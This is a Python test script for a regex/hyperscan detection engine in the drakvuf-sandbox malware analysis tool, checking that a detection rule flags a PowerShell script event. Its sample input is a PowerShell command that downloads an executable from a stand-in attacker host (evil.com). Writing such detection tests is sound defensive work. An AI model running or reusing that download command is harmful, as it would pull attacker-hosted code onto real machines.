#!/usr/bin/env python3
"""Test regex matching in the detection engine."""

import sys
sys.path.insert(0, '/opt/drakvuf-sandbox')

from unittest.mock import Mock
from drakrun.analyzer.postprocessing.plugins.detection import context
from drakrun.analyzer.postprocessing.plugins.detection.models import PowerShellScriptEvent
from drakrun.analyzer.postprocessing.plugins.detection.rules.call_transformers import CallTransformers
from drakrun.analyzer.postprocessing.plugins.detection.engine import DetectionEngine

# Mock the process tree
context.process_tree = Mock()

# Create a mock context
mock_context = Mock()
mock_context.process_tree = context.process_tree
mock_context.analysis_dir = Mock()

# Create a PowerShell script event
try:
    event = PowerShellScriptEvent(
        evtid=1,
        timestamp='test',
        pid=1234,
        process_name='test.exe',
        script_content='Invoke-WebRequest -Uri "http://evil.com/WriteProcessMemory.exe"',
    )
except Exception as e:
    print(e)

# Create engine and register rule
with DetectionEngine(mock_context) as engine:
    rule = CallTransformers()
    engine.register_rule(rule)

    # Check if pattern is registered
    print(f'Hyperscan index: {dict(engine._hyperscan_index)}')
    if PowerShellScriptEvent in engine._hyperscan_index:
        print(f'PowerShellScriptEvent indexes: {dict(engine._hyperscan_index[PowerShellScriptEvent])}')
        if 'script_content' in engine._hyperscan_index[PowerShellScriptEvent]:
            matcher = engine._hyperscan_index[PowerShellScriptEvent]['script_content']
            print(f'Matcher patterns: {list(matcher._patterns.keys())}')
            print(f'Matcher pattern IDs: {list(matcher._patterns.values())}')
            print(f'Matcher callbacks: {dict(matcher._pattern_callbacks)}')
            matches = matcher.match(event.script_content)
            print(f'Matches for test string: {matches}')

    print('\nProcessing event...')
    engine.process(event)
    print(f'Findings: {len(context.findings)}')
    for finding in context.findings:
        print(f'  - {finding.title}')
